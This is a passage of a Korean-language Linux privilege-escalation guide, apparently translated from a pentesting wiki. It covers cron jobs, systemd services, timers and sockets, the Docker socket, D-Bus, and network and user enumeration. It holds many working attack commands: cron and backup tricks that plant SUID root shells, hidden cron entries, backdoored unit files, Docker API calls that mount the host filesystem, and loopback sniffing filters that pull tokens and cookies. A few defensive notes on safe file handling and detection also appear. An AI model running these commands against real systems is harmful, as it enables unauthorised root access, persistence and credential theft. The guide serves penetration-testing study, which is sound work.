실제로 예약된 스크립트와 스크립트가 여는 입력 경로를 추적하세요. 로그 파일 자체에 쓰기 권한이 없더라도, 고정 비트가 설정되지 않은 상위 디렉터리에 쓰기 및 탐색 권한이 있는 사용자는 해당 디렉터리 항목을 바꿀 수 있습니다. `namei -l`을 사용하면 이러한 권한을 구분하는 데 도움이 됩니다. 다른 로그 경로에 쓰기 권한이 있거나, 예약 작업을 확인할 수 없거나, 파서가 해당 필드를 Bash 산술식으로 평가하지 않는다면 이 경로가 성립한다고 볼 수 없습니다.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>cron 스크립트 덮어쓰기 및 심볼릭 링크

**cron 스크립트를 수정할 수 있다면** , root 권한으로 실행되는 경우 아주 쉽게 셸을 얻을 수 있습니다:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

root 권한으로 실행되는 스크립트가 **사용자가 완전히 접근할 수 있는 디렉터리**를 사용한다면, 해당 폴더를 삭제하고 **사용자가 제어하는 스크립트가 있는 다른 디렉터리를 가리키는 심볼릭 링크를 만들면** 도움이 될 수도 있습니다.

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>심볼릭 링크 검증 및 더 안전한 파일 처리

경로를 사용해 파일을 읽거나 쓰는 권한 상승 스크립트/바이너리를 검토할 때는 링크가 어떻게 처리되는지 확인하세요:

- `stat()`은 심볼릭 링크를 따라가 대상의 메타데이터를 반환합니다.
- `lstat()`은 링크 자체의 메타데이터를 반환합니다.
- `readlink -f`와 `namei -l`은 최종 대상을 확인하고 각 경로 구성 요소의 권한을 보여 줍니다.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

방어자/개발자가 심볼릭 링크 악용을 막기 위해 사용할 수 있는 더 안전한 방식:

- `O_EXCL`을 `O_CREAT`와 함께 사용: 경로가 이미 존재하면 실패합니다(공격자가 미리 만들어 둔 링크/파일을 차단).
- `openat()`: 신뢰할 수 있는 디렉터리 파일 디스크립터를 기준으로 작업합니다.
- `mkstemp()`: 안전한 권한으로 임시 파일을 원자적으로 생성합니다.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>쓰기 가능한 페이로드를 사용하는 사용자 지정 서명 cron 바이너리
root cron 작업이 실행하는 바이너리 자체를 일반 사용자가 수정할 수 있다면 권한 경계를 넘을 수 있지만, 사용자 지정 서명 검사를 통해 서명되지 않은 교체물을 거부할 수 있습니다. 문서화된 사례에서 root 소유 ELF의 모드는 `0760`이었으며, 이에 따라 해당 그룹의 구성원은 파일을 쓸 수 있고 root 소유자는 실행할 수 있었습니다. 공개된 프로세스 추적에는 작업이 바이너리를 실행하기 전에 `objcopy`가 `.text_sig`를 추출하는 모습이 나타났습니다. 검증기 스크립트 전체는 읽을 수 없었습니다.<sup>[[2]](#references)</sup>

성공한 교체물은 유출된 개인 서명 키를 ELF 서명 도구와 함께 사용해 서명되었습니다. 해당 [형식 문서](https://github.com/NUAA-WatchDog/linux-elf-binary-signer)에는 실행 파일의 `.text`에서 파생된 서명 섹션이 설명되어 있습니다. 인증서나 일치하는 문자열을 `.text_sig`에 추가하는 것만으로는 확인할 수 없는 검증기를 통과한다고 볼 근거가 없습니다. 쓰기 가능한 서명된 바이너리가 악용 가능한지 결론 내리기 전에 실제 예약 경로, 유효 쓰기 권한, root 권한으로의 실행 여부, 검증기 정책을 확인하세요. `.text_sig` 섹션 자체는 검토 시 참고할 단서일 뿐입니다.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>자주 실행되는 cron 작업

프로세스를 모니터링하여 1분, 2분 또는 5분마다 실행되는 프로세스를 찾을 수 있습니다. 이를 이용해 권한을 상승시킬 수 있을지도 모릅니다.

예를 들어 **1분 동안 0.1초 간격으로 모니터링하고**, **실행 횟수가 적은 명령어 순으로 정렬한 뒤** 가장 많이 실행된 명령어를 삭제하려면 다음과 같이 하면 됩니다:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**또한 다음을 사용할 수도 있습니다:** [**pspy**](https://github.com/DominicBreuker/pspy/releases)(시작되는 모든 프로세스를 모니터링하고 목록으로 표시합니다).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>공격자가 설정한 모드 비트를 보존하는 루트 백업(pg_basebackup)

루트 소유 cron 작업에서 `pg_basebackup`(또는 재귀 복사 명령)을 쓰기 가능한 데이터베이스 디렉터리에 실행한다면, **SUID/SGID 바이너리**를 심어 백업 출력 위치에 동일한 모드 비트와 함께 **root:root** 소유로 다시 복사되게 할 수 있습니다.<sup>[[26]](#references)</sup>

일반적인 발견 절차(권한이 낮은 DB 사용자로):
- `pspy`를 사용해 매분 다음과 같은 명령을 호출하는 루트 cron 작업을 찾아냅니다.`/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`
- 소스 클러스터(예: `/var/lib/postgresql/14/main`)에 쓰기 권한이 있고, 작업이 실행된 후 대상(`/opt/backups/current`)의 소유자가 root로 바뀌는지 확인합니다.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

이는 `pg_basebackup`이 클러스터를 복사할 때 파일 모드 비트를 보존하기 때문입니다. root로 실행되면 대상 파일은 **root 소유권과 공격자가 선택한 SUID/SGID**를 물려받습니다. 권한을 보존하면서 실행 가능한 위치에 쓰는 유사한 권한 상승 백업/복사 루틴은 모두 취약합니다.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>보이지 않는 cron 작업

개행 문자 없이 주석 뒤에 **캐리지 리턴을 넣어** cron 작업을 만들 수 있으며, 이 경우에도 cron 작업은 실행됩니다. 예시(캐리지 리턴 문자에 유의):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

이런 종류의 은밀한 항목을 찾으려면 제어 문자를 표시하는 도구로 cron 파일을 검사합니다:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>서비스

### <span class="translation-source-anchor" id="writable-service-files"></span>쓰기 가능한 _.service_ 파일

쓸 수 있는 `.service` 파일이 있는지 확인하세요. 가능하다면 서비스가 **시작**될 때 **백도어를** **실행하도록** 파일을 **수정할 수 있습니다** , **재시작**되거나 **중지**될 때도 마찬가지입니다(컴퓨터가 재부팅될 때까지 기다려야 할 수도 있습니다).\
예를 들어 .service 파일 안에 **`ExecStart=/tmp/script.sh`** 를 사용해 백도어를 만들 수 있습니다.

### <span class="translation-source-anchor" id="writable-service-binaries"></span>쓰기 가능한 서비스 바이너리

서비스가 실행하는 바이너리에 **쓰기 권한이 있다면**, 해당 바이너리를 백도어로 바꿀 수 있습니다. 그러면 서비스를 다시 실행할 때 백도어가 실행됩니다.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH - 상대 경로

다음 명령으로 **systemd**에서 사용하는 PATH를 확인할 수 있습니다:

```bash
systemctl show-environment
```

PATH에 포함된 폴더 중 쓰기 가능한 곳이 **있다면** **권한을 상승**할 수 있습니다. 다음과 같은 서비스 설정 파일에서 **사용 중인 상대 경로**를 찾아야 합니다:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

쓰기 가능한 systemd PATH 폴더에 상대 경로 바이너리와 **같은 이름의** **실행 파일**을 만든 다음, 서비스에서 취약한 작업(**시작**, **중지**, **다시 불러오기**)을 실행하도록 하면, **백도어가 실행됩니다** (권한이 없는 사용자는 보통 서비스를 시작하거나 중지할 수 없지만, `sudo -l`을 사용할 수 있는지 확인하세요).

**`man systemd.service`에서 서비스에 관해 자세히 알아보세요.**

## <span class="translation-source-anchor" id="timers"></span>**타이머**

**타이머**는 이름이 `**.timer**`로 끝나는 systemd 유닛 파일로, `**.service**` 파일이나 이벤트를 제어합니다. **타이머**는 달력 시간 이벤트와 단조 시간 이벤트를 기본 지원하고 비동기적으로 실행될 수 있어 cron의 대안으로 사용할 수 있습니다.

다음 명령어로 모든 타이머를 열거할 수 있습니다:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>쓰기가 가능한 타이머

타이머를 수정할 수 있다면, systemd.unit의 일부 항목(예: `.service` 또는 `.target`)을 실행하도록 설정할 수 있습니다.

```bash
Unit=backdoor.service
```

문서에서 Unit에 대한 설명을 확인할 수 있습니다:

> 이 타이머가 만료될 때 활성화할 유닛입니다. 인수는 접미사가 ".timer"가 아닌 유닛 이름입니다. 지정하지 않으면 이 값은 접미사를 제외하고 타이머 유닛과 이름이 같은 서비스로 기본 설정됩니다. (위 내용을 참조하세요.) 활성화되는 유닛 이름과 타이머 유닛 이름은 접미사만 다르고 동일하게 지정하는 것이 좋습니다.

따라서 이 권한을 악용하려면 다음을 수행해야 합니다:

- **쓰기가 가능한 바이너리를 실행하는** systemd 유닛(예: `.service`)을 찾습니다.
- **상대 경로를 실행하는** systemd 유닛을 찾고, 해당 실행 파일을 가장하기 위해 **systemd PATH**에 대한 **쓰기 권한**이 있어야 합니다.

**`man systemd.timer`에서 타이머에 관해 자세히 알아보세요.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**타이머 활성화**

타이머를 활성화하려면 루트 권한으로 다음을 실행해야 합니다:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

**timer**는 `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`에 심볼릭 링크를 생성하여 **활성화**된다는 점에 유의하세요.

## <span class="translation-source-anchor" id="sockets"></span>소켓

유닉스 도메인 소켓(UDS)은 클라이언트-서버 모델에서 같은 컴퓨터 또는 서로 다른 컴퓨터 간의 **프로세스 통신**을 가능하게 합니다. 컴퓨터 간 통신에 표준 유닉스 파일 디스크립터를 사용하며, `.socket` 파일을 통해 설정합니다.<sup>[[14]](#references)</sup>

소켓은 `.socket` 파일을 사용해 구성할 수 있습니다.

**`man systemd.socket`에서 소켓에 관해 자세히 알아보세요.** 이 파일에서는 다음과 같은 몇 가지 흥미로운 매개변수를 구성할 수 있습니다:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: 이 옵션들은 서로 다르지만, 소켓이 **어디에서 수신 대기할지 나타내는** 요약 정보를 사용합니다(AF_UNIX 소켓 파일의 경로, 수신 대기할 IPv4/6 주소 및/또는 포트 번호 등).
- `Accept`: 불리언 값을 받습니다. **true**이면 들어오는 연결마다 **서비스 인스턴스가 생성**되고 연결 소켓만 해당 인스턴스에 전달됩니다. **false**이면 수신 대기 소켓 자체가 모두 **시작된 서비스 유닛에 전달**되며, 모든 연결을 처리하는 서비스 유닛은 하나만 생성됩니다. 이 값은 데이터그램 소켓과 FIFO에서는 무시됩니다. 이러한 경우에는 단일 서비스 유닛이 들어오는 모든 트래픽을 처리합니다. **기본값은 false**입니다. 성능을 고려할 때, 새 데몬은 `Accept=no`에 적합한 방식으로만 작성하는 것이 좋습니다.
- `ExecStartPre`, `ExecStartPost`: 하나 이상의 명령줄을 받으며, 수신 대기 **소켓**/FIFO가 **생성**되고 바인딩되기 **전** 또는 **후**에 각각 실행됩니다. 명령줄의 첫 번째 토큰은 절대 파일 이름이어야 하며, 그 뒤에 프로세스에 전달할 인수가 와야 합니다.
- `ExecStopPre`, `ExecStopPost`: 추가 **명령**으로, **먼저 실행되거나** **나중에** 수신 대기 중인 **소켓**/FIFO가 각각 **닫히고** 제거됩니다.
- `Service`: **수신 트래픽**이 있을 때 **활성화할** **서비스** 유닛 이름을 지정합니다. 이 설정은 Accept=no인 소켓에만 사용할 수 있습니다. 기본값은 소켓과 이름이 같은 서비스입니다(접미사는 대체됨). 대부분의 경우 이 옵션은 사용할 필요가 없습니다.

### <span class="translation-source-anchor" id="writable-socket-files"></span>쓰기 가능한 .socket 파일

**쓰기 가능한** `.socket` 파일을 찾으면 `[Socket]` 섹션의 맨 앞에 `ExecStartPre=/home/kali/sys/backdoor`와 같은 항목을 **추가**하면 됩니다. 그러면 소켓이 생성되기 전에 백도어가 실행됩니다. 따라서 **컴퓨터가 재부팅될 때까지 기다려야 할 가능성이 높습니다.**\
_백도어가 실행되려면 시스템이 해당 소켓 파일 설정을 사용하고 있어야 합니다._

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>소켓 활성화 + 쓰기 가능한 유닛 경로(누락된 서비스 생성)

영향이 큰 또 다른 잘못된 구성은 다음과 같습니다.

- `Accept=no`인 소켓 유닛과 `Service=<name>.service`
- 참조된 서비스 유닛이 누락되어 있음
- 공격자가 `/etc/systemd/system`(또는 다른 유닛 검색 경로)에 쓸 수 있음

이 경우 공격자는 `<name>.service`를 만든 다음 소켓으로 트래픽을 보내 systemd가 새 서비스를 루트 권한으로 로드하고 실행하도록 할 수 있습니다.

간단한 흐름:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>쓰기 가능한 소켓

**쓰기 가능한 소켓을 식별했다면** (_여기서 말하는 것은 Unix 소켓이지 설정 `.socket` 파일이 아닙니다_), 해당 소켓과 **통신할 수 있으며** 취약점을 악용할 수도 있습니다.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Unix 소켓 열거

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>원시 연결

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**악용 예:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP 소켓

HTTP 요청을 수신 대기하는 **소켓이 있을 수 있습니다** (_.socket 파일이 아니라 Unix 소켓으로 작동하는 파일을 말합니다_). 다음 명령으로 확인할 수 있습니다.

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

소켓이 **HTTP 요청에 응답하면** , 소켓과 **통신하여** 취약점을 **악용할 수도 있습니다**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>쓰기 가능한 Docker 소켓

일반적으로 `/var/run/docker.sock`에 있는 Docker 소켓은 안전하게 보호해야 하는 중요한 파일입니다. 기본적으로 `root` 사용자와 `docker` 그룹 구성원이 쓸 수 있습니다. 이 소켓에 대한 쓰기 권한이 있으면 권한 상승으로 이어질 수 있습니다. 권한 상승 방법과 Docker CLI를 사용할 수 없을 때의 대안을 살펴보겠습니다.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Docker CLI를 이용한 권한 상승**

Docker 소켓에 대한 쓰기 권한이 있다면 다음 명령을 사용해 권한을 상승시킬 수 있습니다.<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

이 명령을 사용하면 호스트 파일 시스템에 대한 루트 수준의 접근 권한으로 컨테이너를 실행할 수 있습니다.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Docker API 직접 사용**

Docker CLI를 사용할 수 없는 경우에도 Unix 소켓을 통해 원시 HTTP 요청을 보내 Docker 소켓을 악용할 수 있습니다. 가장 안정적인 절차는 다음과 같습니다.

- 호스트 루트를 바인드 마운트한 장기 실행 헬퍼 컨테이너를 만듭니다.
- 컨테이너를 시작합니다.
- 헬퍼 컨테이너 내에 `exec` 인스턴스를 만듭니다.
- `exec` 인스턴스를 시작하고 API를 통해 출력을 가져옵니다.

**Docker 이미지 나열**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**헬퍼 컨테이너 만들기 및 시작**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**exec 인스턴스 만들기**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**exec 인스턴스 시작 및 출력 읽기**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

이 방법은 `attach`를 `socat` 또는 `nc -U`로 직접 조작하는 것보다 일반적으로 더 안정적입니다. `/:/host`를 사용하는 헬퍼를 만들 수 있으면, 추가 `exec` 인스턴스를 사용해 `/host/root/...`와 같은 파일을 읽거나, `/host/root/.ssh`에 SSH 키를 추가하거나, 호스트 시작 파일을 수정할 수 있습니다.

### <span class="translation-source-anchor" id="others"></span>기타

**`docker` 그룹에 속해 있어** Docker 소켓에 대한 쓰기 권한이 있는 경우, [**권한을 상승시킬 수 있는 방법이 더 있습니다**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). 만약 [**Docker API가 포트에서 수신 대기 중이라면** 이를 침해할 수도 있습니다](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

다음에서 **컨테이너 탈출 또는 컨테이너 런타임 악용을 통한 권한 상승의 다른 방법**을 확인하세요.


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd(ctr) 권한 상승

**`ctr`** 명령을 사용할 수 있다면 다음 페이지를 읽어 보세요. **이 명령을 악용해 권한을 상승시킬 수 있습니다**.


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**RunC** 권한 상승

**`runc`** 명령을 사용할 수 있다면, 다음 페이지를 읽어 보세요. **이를 악용해 권한을 상승시킬 수 있습니다**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus는 애플리케이션이 효율적으로 상호 작용하고 데이터를 공유할 수 있게 해주는 정교한 **프로세스 간 통신(IPC) 시스템**입니다. 현대적인 Linux 시스템을 염두에 두고 설계된 D-Bus는 다양한 형태의 애플리케이션 통신을 위한 강력한 프레임워크를 제공합니다.<sup>[[16]](#references)</sup>

이 시스템은 다목적으로 사용할 수 있으며, **향상된 UNIX 도메인 소켓**을 연상시키는 기본 IPC를 지원해 프로세스 간 데이터 교환을 개선합니다. 또한 이벤트나 신호를 브로드캐스트하여 시스템 구성 요소 간의 원활한 통합을 지원합니다. 예를 들어, Bluetooth 데몬이 수신 전화에 관한 신호를 보내면 음악 플레이어가 음소거되어 사용자 경험을 향상할 수 있습니다. 뿐만 아니라 D-Bus는 원격 객체 시스템을 지원하여 애플리케이션 간의 서비스 요청과 메서드 호출을 간소화하고, 기존에는 복잡했던 프로세스를 효율적으로 처리할 수 있게 합니다.

D-Bus는 **허용/거부 모델**에 따라 작동하며, 일치하는 정책 규칙의 누적 효과를 바탕으로 메시지 권한(메서드 호출, 신호 전송 등)을 관리합니다. 이러한 정책은 버스와의 상호 작용을 지정하며, 권한 악용을 통한 권한 상승을 허용할 수도 있습니다.

`/etc/dbus-1/system.d/wpa_supplicant.conf`에 있는 이러한 정책의 예는 루트 사용자가 `fi.w1.wpa_supplicant1`을 소유하고, 해당 대상으로 메시지를 보내고 메시지를 받을 수 있는 권한을 자세히 설명합니다.

사용자나 그룹이 지정되지 않은 정책은 모든 사용자와 그룹에 적용되며, "default" 컨텍스트 정책은 다른 특정 정책으로 다뤄지지 않는 모든 대상에 적용됩니다.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**D-Bus 통신을 열거하고 악용하는 방법을 여기에서 알아보세요:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**네트워크**

네트워크를 열거하고 시스템의 위치를 파악하는 일은 언제나 흥미롭습니다.

### <span class="translation-source-anchor" id="generic-enumeration"></span>일반적인 열거

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

활성화된 `/etc/inetd.conf` 항목에서 GNU Inetutils `telnetd`를 루트로 실행한다면, 포트가 루프백에만 바인딩되어 있더라도 구성된 바이너리 버전과 로컬 리스너를 확인하세요. GNU Inetutils 1.9.3부터 2.7까지에는 클라이언트가 제공한 `USER` 값이 `login -f`에 전달되는 [Telnet 인증 우회 취약점](https://seclists.org/oss-sec/2026/q1/89)이 있었습니다(CVE-2026-24061). 프로세스 또는 버전 문자열은 징후일 뿐입니다. 노출된 것으로 판단하기 전에 공급업체의 패치 적용 여부와 실제 데몬을 확인하세요. 자세한 내용은 [Telnet 가이드](../../../network-services-pentesting/pentesting-telnet.md)를 참조하세요.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>아웃바운드 필터링 신속 점검

호스트에서 명령을 실행할 수 있지만 콜백이 실패한다면 DNS, 전송, 프록시, 라우트 필터링을 빠르게 구분하세요:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>열린 포트

시스템에 접속하기 전에는 상호 작용할 수 없었던 네트워크 서비스가 실행 중인지 항상 확인하세요:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

바인딩 대상을 기준으로 리스너를 분류하세요:

- `0.0.0.0` / `[::]`: 모든 로컬 인터페이스에서 노출됩니다.
- `127.0.0.1` / `::1`: 로컬에서만 접근 가능(터널/포워딩에 적합한 후보).
- 특정 내부 IP(예: `10.x`, `172.16/12`, `192.168.x`, `fe80::`): 일반적으로 내부 네트워크 구간에서만 접근할 수 있습니다.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>로컬 전용 서비스 점검 워크플로

호스트를 장악하면 `127.0.0.1`에 바인딩된 서비스에 셸에서 처음으로 접근할 수 있는 경우가 많습니다. 간단한 로컬 점검 절차는 다음과 같습니다.

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>네트워크 스캐너로서의 LinPEAS(네트워크 전용 모드)

로컬 PE 검사 외에도 linPEAS는 네트워크 스캐너로만 실행할 수 있습니다. `$PATH`에서 사용 가능한 바이너리(대개 `fping`, `ping`, `nc`, `ncat`)를 사용하며 도구를 설치하지 않습니다.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

`-d`, `-p` 또는 `-i`를 `-t` 없이 전달하면 linPEAS는 순수 네트워크 스캐너로 동작합니다(나머지 권한 상승 검사 건너뜀).

### <span class="translation-source-anchor" id="sniffing"></span>스니핑

트래픽을 스니핑할 수 있는지 확인하세요. 가능하다면 자격 증명을 획득할 수 있습니다.

```
timeout 1 tcpdump
```

빠르게 해볼 수 있는 점검:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

루프백(`lo`)은 침해 후 특히 유용합니다. 내부 전용 서비스가 그곳에서 토큰/쿠키/자격 증명을 노출하는 경우가 많기 때문입니다.

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

지금 캡처하고 나중에 분석:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>사용자

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>일반 열거

자신이 **누구인지** , 어떤 **권한**이 있는지, 시스템에 어떤 **사용자**가 있는지, 누가 **로그인**할 수 있는지, 누가 **루트 권한을** 갖는지 확인하세요:

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>큰 UID

일부 Linux 버전에는 **UID > INT_MAX**인 사용자가 권한을 상승할 수 있는 버그가 있었습니다. 자세한 정보: [여기](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [여기](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) 및 [여기](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**다음 명령으로 익스플로잇하세요** : **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>그룹

루트 권한을 부여할 수 있는 **그룹의 구성원인지** 확인하세요:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>클립보드

가능하다면 클립보드에 흥미로운 내용이 있는지 확인하세요.

```bash
if [ `which xclip 2>/dev/null` ]; then
